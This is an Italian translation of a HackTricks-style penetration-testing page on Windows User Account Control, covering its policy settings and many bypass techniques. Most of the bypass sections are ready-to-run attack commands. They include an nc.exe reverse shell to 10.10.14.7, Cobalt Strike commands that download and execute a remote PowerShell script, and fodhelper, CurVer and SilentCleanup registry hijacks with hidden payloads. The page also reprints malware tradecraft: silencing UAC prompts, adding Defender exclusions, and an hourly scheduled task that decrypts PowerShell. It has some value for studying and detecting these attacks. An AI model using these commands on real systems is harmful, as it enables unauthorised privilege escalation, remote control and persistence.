# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Controllo dell'account utente

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Il Controllo dell'account utente (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) è una funzionalità che consente di **richiedere il consenso per le attività con privilegi elevati**. Le applicazioni hanno livelli di `integrity` diversi e un programma con un **livello elevato** può eseguire attività che **potrebbero compromettere il sistema**. Quando UAC è abilitato, le applicazioni e le attività vengono sempre **eseguite nel contesto di sicurezza di un account non amministratore** , a meno che un amministratore non autorizzi esplicitamente tali applicazioni/attività ad accedere al sistema con privilegi di amministratore. È una funzionalità pratica che protegge gli amministratori da modifiche involontarie, ma non è considerata un limite di sicurezza.<sup>[[2]](#references)</sup>

Per ulteriori informazioni sui livelli di integrità:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Quando UAC è attivo, a un utente amministratore vengono assegnati 2 token: un token utente standard, per eseguire le normali attività con integrità media, e uno con i privilegi di amministratore.

Questa [pagina](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) spiega in modo approfondito il funzionamento di UAC e include il processo di accesso, l'esperienza utente, e l'architettura di UAC.<sup>[[2]](#references)</sup> Gli amministratori possono usare i criteri di sicurezza per configurare il funzionamento di UAC in base alle esigenze specifiche della propria organizzazione a livello locale (usando secpol.msc), oppure configurarli e distribuirli tramite gli oggetti Criteri di gruppo (GPO) in un ambiente di dominio Active Directory. Le varie impostazioni sono illustrate in dettaglio [qui](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Per UAC è possibile configurare 10 impostazioni dei Criteri di gruppo. La tabella seguente fornisce ulteriori dettagli:

| Impostazione dei Criteri di gruppo                                                                                                                                                                                                                                                                                                                                                           | Chiave del Registro di sistema                | Impostazione predefinita                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Controllo dell'account utente: modalità Approvazione amministratore per l'account Amministratore predefinito](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Disabilitato)                                             |
| [Controllo dell'account utente: comportamento della richiesta di elevazione per gli amministratori in modalità Approvazione amministratore](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Richiedi il consenso per i file binari non Windows nel desktop protetto) |
| [Controllo dell'account utente: comportamento della richiesta di elevazione per gli utenti standard](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Richiedi le credenziali nel desktop protetto)         |
| [Controllo dell'account utente: rileva le installazioni di applicazioni e richiedi l'elevazione](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Abilitata; disabilitata per impostazione predefinita nelle edizioni Enterprise)           |
| [Controllo dell'account utente: eleva solo gli eseguibili firmati e convalidati](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Disabilitato)                                             |
| [Controllo dell'account utente: eleva solo le applicazioni UIAccess installate in percorsi sicuri](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Abilitato)                                              |
| [Controllo dell'account utente: esegui tutti gli amministratori in modalità Approvazione amministratore](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Abilitato)                                              |
| [Controllo dell'account utente: consenti alle applicazioni UIAccess di richiedere l'elevazione senza usare il desktop protetto](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Disabilitato)                                             |
| [Controllo dell'account utente: passa al desktop protetto quando viene richiesta l'elevazione](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Abilitato)                                              |
| [Controllo dell'account utente: virtualizza gli errori di scrittura di file e registro nelle posizioni specifiche dell'utente](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Abilitato)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Criteri per l'installazione di software in Windows

I **criteri di sicurezza locali** ("secpol.msc" nella maggior parte dei sistemi) sono configurati per impostazione predefinita in modo da **impedire agli utenti non amministratori di installare software**. Ciò significa che, anche se un utente non amministratore può scaricare il programma di installazione del software, non potrà eseguirlo senza un account amministratore.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Chiavi del registro per forzare UAC a richiedere l'elevazione

Come utente standard senza privilegi di amministratore, puoi fare in modo che all'account «standard» venga **richiesto di fornire le credenziali da UAC** quando tenta di eseguire determinate azioni. Questa operazione richiede la modifica di determinate **chiavi del registro**, per le quali sono necessarie autorizzazioni di amministratore, a meno che non sia possibile sfruttare un **bypass di UAC** o l'autore dell'attacco non abbia già effettuato l'accesso come amministratore.

Anche se l'utente appartiene al gruppo **Administrators** , queste modifiche lo obbligano a **inserire nuovamente le credenziali del proprio account** per eseguire operazioni amministrative.

**In pratica, questa operazione è utile solo se si dispone già di un token con privilegi elevati, di un bypass di UAC o di una configurazione errata che consente di modificare queste chiavi; in caso contrario, la scrittura nel registro viene bloccata.**

Le chiavi e le voci del registro da modificare sono le seguenti (con i rispettivi valori predefiniti tra parentesi):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

È possibile eseguire questa operazione anche manualmente tramite lo strumento Criteri di sicurezza locali. Dopo la modifica, per eseguire operazioni amministrative viene richiesto all'utente di inserire nuovamente le proprie credenziali.

### <span class="translation-source-anchor" id="note"></span>Nota

**Il Controllo dell'account utente non è un confine di sicurezza.** Pertanto, gli utenti standard non possono uscire dai propri account e ottenere privilegi di amministratore senza sfruttare una vulnerabilità di escalation dei privilegi locali.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Chiedere a un utente l'«accesso completo al computer»

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Privilegi UAC

- La modalità protetta di Internet Explorer usa controlli di integrità per impedire ai processi con un livello di integrità elevato (come i browser Web) di accedere a dati con un livello di integrità basso (come la cartella dei file temporanei di Internet). A questo scopo, il browser viene eseguito con un token a basso livello di integrità. Quando il browser tenta di accedere ai dati archiviati nella zona a basso livello di integrità, il sistema operativo controlla il livello di integrità del processo e concede l'accesso di conseguenza. Questa funzionalità aiuta a impedire che gli attacchi di esecuzione di codice remoto accedano ai dati sensibili del sistema.
- Quando un utente accede a Windows, il sistema crea un token di accesso che contiene un elenco dei privilegi dell'utente. I privilegi sono definiti come la combinazione dei diritti e delle capacità di un utente. Il token contiene anche un elenco delle credenziali dell'utente, ovvero le credenziali usate per autenticare l'utente nel computer e nelle risorse di rete.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Accesso automatico

Per configurare Windows in modo che all'avvio acceda automaticamente un utente specifico, imposta la **chiave del Registro di sistema `AutoAdminLogon`**. È utile negli ambienti kiosk o a scopo di test. Usala solo su sistemi sicuri, poiché la password viene esposta nel Registro di sistema.

Imposta le seguenti chiavi usando l'Editor del Registro di sistema o `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = nomeutente
  - `DefaultPassword` = password

Per ripristinare il normale comportamento di accesso, imposta `AutoAdminLogon` su 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Elusione UAC

> [!TIP]
> Nota: se hai accesso grafico alla macchina vittima, eludere l'UAC è semplice: quando compare la richiesta UAC, basta fare clic su «Sì».

L'elusione dell'UAC è necessaria nella seguente situazione: **l'UAC è attivato, il processo è in esecuzione in un contesto con integrità media e l'utente appartiene al gruppo Administrators**.

È importante sottolineare che **eludere l'UAC è molto più difficile quando il livello di sicurezza è il più alto (Sempre) rispetto a quando è impostato su uno qualsiasi degli altri livelli (Predefinito).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Verifica rapida da una shell con integrità media

Prima di tentare un'elusione, verifica di trovarti nello scenario corretto e confronta la build dell'host con i metodi noti e funzionanti:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Note pratiche:
- Se `EnableLUA=0`, non serve eludere l'UAC: qualsiasi token di amministratore può richiedere direttamente un livello di integrità elevato.
- `ConsentPromptBehaviorAdmin=2` o `5` è lo scenario tipico per le elusioni basate su elevazione automatica o COM.
- `Always Notify` alza l'asticella, ma dovresti comunque verificare la build esatta invece di presumere che il metodo non funzioni: UACME continua a documentare alcuni metodi `AlwaysNotify compatible` nelle build moderne di Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC disabilitato

Se UAC è già disabilitato (`ConsentPromptBehaviorAdmin` è **`0`**), puoi **eseguire una shell inversa con privilegi di amministratore** (livello di integrità elevato) usando qualcosa come:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Elusione di UAC tramite duplicazione dei token

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>RPC locale + oggetto di debug riutilizzabile

L'interfaccia RPC locale di AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` può creare un processo con il debug abilitato. I processi creati tramite debug sullo stesso thread condividono l'oggetto di debug del thread; un evento di debug della creazione contiene un handle del processo con accesso completo, anche quando il risultato RPC concede solo un accesso limitato. Questo rende il riutilizzo dell'oggetto di debug una tecnica per aggirare UAC, utilizzabile da un membro del gruppo Administrators con integrità media.<sup>[[11]](#references)[[12]](#references)</sup>

Una sequenza pratica è:<sup>[[11]](#references)[[12]](#references)</sup>

1. Chiama il metodo RPC locale (direttamente o tramite `NdrAsyncClientCall`) per creare un processo sacrificabile non elevato con il debug abilitato.
2. Interroga `ProcessDebugObjectHandle` con `NtQueryInformationProcess`, scollegalo con `NtRemoveProcessDebug`, conserva l'oggetto e termina il processo sacrificabile.
3. Usa la stessa interfaccia RPC per creare un processo attendibile con elevazione automatica, quindi associa l'oggetto salvato al thread chiamante tramite `DbgUiSetThreadDebugObject`.
4. Chiama `WaitForDebugEvent` e acquisisci l'handle del processo nell'evento `CREATE_PROCESS_DEBUG_EVENT`; duplicalo con `NtDuplicateObject` prima di continuare.
5. Fornisci l'handle duplicato a `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` e avvia il payload con una struttura estesa di informazioni di avvio. In questo modo riutilizzi il contesto del processo elevato e fai apparire attendibile la relazione padre-figlio del processo figlio.

Cerca la breve sequenza, non solo il binario con elevazione automatica: creazione di processi tramite RPC locale di AppInfo, query di `ProcessDebugObjectHandle`, distacco/riaggancio del debugger, un evento di debug di creazione immediato, duplicazione dell'handle, e un processo figlio il cui padre registrato non corrisponde al processo che ha eseguito le API di creazione.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>«Elusione» **molto** semplice di UAC (accesso completo al file system)

Se hai una shell con un utente appartenente al gruppo Administrators, puoi **montare la condivisione C$** tramite SMB (file system) su un nuovo disco locale e avrai **accesso a tutto il contenuto del file system** (persino alla cartella home dell'amministratore).

> [!WARNING]
> **A quanto pare, questo trucco non funziona più**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Elusione di UAC con Cobalt Strike

Le tecniche di Cobalt Strike funzionano solo se UAC non è impostato al livello di sicurezza massimo

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

Anche **Empire** e **Metasploit** dispongono di diversi moduli per **aggirare** **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Interfacce COM con privilegi elevati (`ICMLuaUtil` / `CMSTPLUA`)

Gli oggetti COM con elevazione automatica restano un vettore pratico per aggirare UAC nelle build moderne. UACME continua a indicare `ICMLuaUtil` come funzionante nelle versioni attuali di Windows, e gli strumenti offensivi continuano ad adattare `CMSTPLUA` combinando un processo desktop interattivo, l'esecuzione a 64 bit e, talvolta, la camuffatura del PEB/processo prima di invocare il COM Elevation Moniker.<sup>[[3]](#references)</sup>

Consigli pratici:
- Preferisci un processo **a 64 bit** nella **sessione interattiva** dell'utente (di solito `explorer.exe` o un suo processo figlio).
- Se una shell grezza non funziona, riprova usando un'implementazione BOF / UACME anziché un wrapper ingenuo di `CreateProcess`.
- L'esecuzione del processo figlio avviene in un **processo separato con privilegi elevati**; molti BOF non elevano sul posto il beacon corrente.

### KRBUACBypass

Documentazione e strumento in [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Exploit per aggirare UAC

[**UACME**](https://github.com/hfiref0x/UACME) è una raccolta di tecniche per aggirare UAC. Compilalo con Visual Studio o MSBuild; la compilazione crea diversi eseguibili (ad esempio, `Source\Akagi\output\x64\Debug\Akagi.exe`), quindi scegli il metodo adatto alla build di destinazione.<sup>[[3]](#references)</sup>\
Attenzione: alcuni metodi di bypass avviano programmi visibili o prompt che possono allertare l'utente.<sup>[[3]](#references)</sup>

UACME indica la **versione di build a partire dalla quale ha iniziato a funzionare ciascuna tecnica**.<sup>[[3]](#references)</sup> Puoi cercare una tecnica compatibile con le tue versioni:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Inoltre, usando [questa](https://en.wikipedia.org/wiki/Windows_10_version_history) pagina puoi ricavare la release di Windows `1607` dalle versioni di build.

Un flusso di lavoro pratico consiste nel **determinare prima la build dell'host** e solo dopo provare il metodo corrispondente:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` confronta rapidamente la build locale con i metodi UAC noti; è utile per scartare velocemente i PoC non validi.<sup>[[4]](#references)</sup>
- `UACME` resta il miglior catalogo pubblico per associare un metodo di bypass a una build precisa. La versione 3.7.1 ha aggiunto i metodi 83–85, mentre la release precedente ha testato nuovamente i metodi esistenti con **Windows 11 25H2**; ricontrolla la tabella dei metodi e le note di rilascio, anziché presumere che un vecchio PoC sia ancora applicabile senza modifiche.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Catene WNF/UIAccess compatibili con Always Notify (UACME 3.7.1)

`Always Notify` non elimina ogni possibilità di aggirare UAC. UACME 3.7.1 implementa tre nuovi metodi x64 che combinano stato dell'ambiente o del protocollo controllato dall'utente con attività di attività pianificate o UIAccess con privilegi elevati e li contrassegna tutti come compatibili con `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** reindirizza `SystemRoot` affinché il trigger WNF `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` faccia caricare lateralmente `unifiedconsent.dll` al processo elevato `taskhostw.exe`. UACME lo documenta a partire dalla build 19041 di Windows 10.
- **84 — TabTip:** usa la stessa tecnica basata su una variabile d'ambiente contro UIAccess `TabTip.exe`, che carica `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` o `rsaenh.dll` a seconda della build; poi passa al contesto UIAccess con integrità elevata risultante. UACME lo documenta a partire da Windows 8.1 / Server 2016.
- **85 — Narrator:** dirotta il protocollo `feedback-hub` specifico dell'utente, controlla Narrator con `Alt+CapsLock+F`, quindi avvia una copia scrivibile di `osk.exe` che carica lateralmente `OskSupport.dll`. Richiede un desktop interattivo ed è documentato a partire da Windows 10 1809 / Server 2019.

Dopo aver compilato i payload unit e Akagi come indicato nella documentazione di UACME, invoca il numero del metodo corrispondente (il comando è facoltativo e, per impostazione predefinita, è `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

I metodi 84 e 85 dipendono da UIAccess e dall'interazione con il desktop, quindi non aspettarti che funzionino senza modifiche dalla Sessione 0 o da una shell di servizio non interattiva. Tutti e tre manipolano lo stato dell'ambiente o del protocollo e predispongono DLL; esamina l'implementazione e rimuovi questi artefatti dopo i test.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Override del loader WebView2 di Quick Assist (Notifica sempre)

Con il controllo UAC classico, l'interfaccia UIAccess firmata `QuickAssist.exe` può avviarsi senza una richiesta di consenso anche con **Notifica sempre**. Il suo loader WebView2 accetta l'override per utente `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder`, con un valore stringa `QuickAssist.exe` che punta alla cartella scelta. Se quella cartella contiene una DLL dell'autore dell'attacco in `EBWebView\x64\EmbeddedBrowserWebView.dll` (o `x86` per una build a 32 bit), la DLL viene caricata all'interno del processo UIAccess a integrità elevata. Questo **non è ancora un token amministratore**: per ottenere privilegi di amministratore, spostati in un processo esistente a integrità elevata con una finestra sullo stesso desktop, oppure avvia un'attività elevata accessibile che ne crei uno, usando il [flusso di lavoro UIAccess con hook della finestra e handle del processo](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Il PoC originale include la DLL WebView2 e la risorsa di versione, scrive l'override temporaneo, avvia `ms-quick-assist:` e poi rimuove i propri artefatti. Compila il PoC e la DLL di esempio, quindi esegui il test da una sessione client interattiva con Quick Assist e WebView2 installati; il metodo **81** di UACME è un'altra implementazione. Non dare per scontato che funzioni nelle build attuali di **Protezione amministratore** : Microsoft ha modificato gli avvii UIAccess in modo che usino un token shadow-admin filtrato, eliminando il prerequisito del profilo utente condiviso per questo override del loader.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Bypass UAC – fodhelper.exe (dirottamento del registro)

Il binario attendibile `fodhelper.exe` viene elevato automaticamente nelle versioni moderne di Windows. All'avvio, interroga il percorso del registro specifico dell'utente indicato di seguito senza convalidare il verbo `DelegateExecute`. Inserendo lì un comando, un processo con integrità media (con un utente appartenente al gruppo Administrators) può avviare un processo con integrità elevata senza una richiesta UAC.

Percorso del registro interrogato da fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Passaggi in PowerShell (imposta il payload, quindi attivalo)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Funziona quando l'utente corrente è membro del gruppo Administrators e il livello UAC è quello predefinito o permissivo (non «Notifica sempre» con restrizioni aggiuntive).
- Usa il percorso `sysnative` per avviare PowerShell a 64 bit da un processo a 32 bit su Windows a 64 bit.
- Il payload può essere qualsiasi comando (PowerShell, cmd o il percorso di un EXE). Per garantire la furtività, evita le interfacce che richiedono un intervento.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Attivazione con `ComputerDefaults.exe` per lo stesso gestore `ms-settings`

`ComputerDefaults.exe` risolve la stessa associazione `ms-settings\Shell\Open\command` specifica dell'utente di `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Dopo aver impostato il comando predefinito e il valore `DelegateExecute` vuoto indicati sopra, usa `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` come attivazione alternativa; non ripetere la configurazione del registro.<sup>[[13]](#references)[[14]](#references)</sup> Restano validi i prerequisiti relativi all'amministratore con integrità media e ai criteri UAC indicati sopra nelle note su `fodhelper.exe`.<sup>[[2]](#references)[[3]](#references)</sup> UACME include questa attivazione a partire da Windows 10 RS4 (build 17134); verificala quindi sulla build di destinazione.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Variante di dirottamento di CurVer/estensione (solo HKCU)

Campioni recenti che abusano di `fodhelper.exe` evitano `DelegateExecute` e invece **reindirizzano il ProgID `ms-settings`** tramite il valore `CurVer` specifico dell'utente. Il binario con elevazione automatica continua a risolvere il gestore sotto `HKCU`, quindi non serve un token amministrativo per inserire le chiavi:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Una volta ottenuta l'elevazione, il malware spesso **disabilita le richieste future** impostando `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` su `0`, quindi attua altre tecniche di elusione delle difese (ad es. `Add-MpPreference -ExclusionPath C:\ProgramData`) e ricrea la persistenza per essere eseguito con integrità elevata. Un'attività di persistenza tipica memorizza su disco uno **script PowerShell crittografato con XOR** e lo decodifica ed esegue in memoria ogni ora:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Questa variante elimina comunque il dropper e lascia solo i payload predisposti; il rilevamento deve quindi basarsi sul monitoraggio del **dirottamento di `CurVer`**, della manomissione di `ConsentPromptBehaviorAdmin`, della creazione di esclusioni di Defender o di attività pianificate che decrittano PowerShell in memoria.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Bypass UAC tramite l'attività `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` avvia `cleanmgr.exe` con privilegi massimi ed espande `%windir%` usando l'ambiente dell'utente. Se controlli `HKCU\Environment\windir`, puoi reindirizzare tale espansione a un comando arbitrario e ottenere l'integrità elevata senza una finestra di consenso.<sup>[[8]](#references)</sup> Vale ancora la pena testare questo metodo nelle build recenti, poiché UACME mantiene attiva la tecnica e le segnalazioni recenti indicano che Windows 11 24H2 potrebbe richiedere solo lievi modifiche alle virgolette.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Se in quella build l'attività racchiude il percorso tra virgolette, riprova facendo terminare il payload con una virgoletta (ad esempio `cmd.exe"`). Al termine dei test, ripulisci sempre `HKCU\Environment\windir`.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Altri bypass UAC

Molte tecniche classiche per aggirare UAC che sfruttano flussi dell'interfaccia utente, oggetti COM o interazioni con il desktop richiedono una **sessione interattiva completa** della vittima; una comune shell `nc.exe` o un servizio in esecuzione in **Sessione 0** spesso non bastano.

Spesso è possibile risolvere il problema usando una sessione **meterpreter** . Esegui la migrazione verso un **processo** con il valore **Sessione** uguale a **1**:

![Imposta ms-settings su un'estensione personalizzata (.thm) e associa tale estensione al nostro payload - Ulteriori bypass di UAC: puoi riuscirci usando una sessione meterpreter. Esegui la migrazione verso un processo con Sessione...](<../../images/image (863).png>)

(_explorer.exe_ dovrebbe funzionare)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Bypass di UAC con interfaccia grafica

Se hai accesso a un'**interfaccia grafica, puoi semplicemente accettare la richiesta UAC** quando appare; non serve davvero un bypass tecnico. Pertanto, ottenere una sessione grafica è spesso sufficiente per superare gli ostacoli pratici introdotti da UAC.

Inoltre, se ottieni una sessione grafica che qualcuno stava usando (potenzialmente tramite RDP), ci sono **alcuni strumenti che verranno eseguiti come amministratore** da cui potresti **eseguire** un **cmd** , per esempio **come amministratore** , direttamente senza che UAC mostri nuovamente una richiesta, ad esempio [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Questo potrebbe essere un po' più **discreto**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Bypass di UAC con forza bruta rumorosa

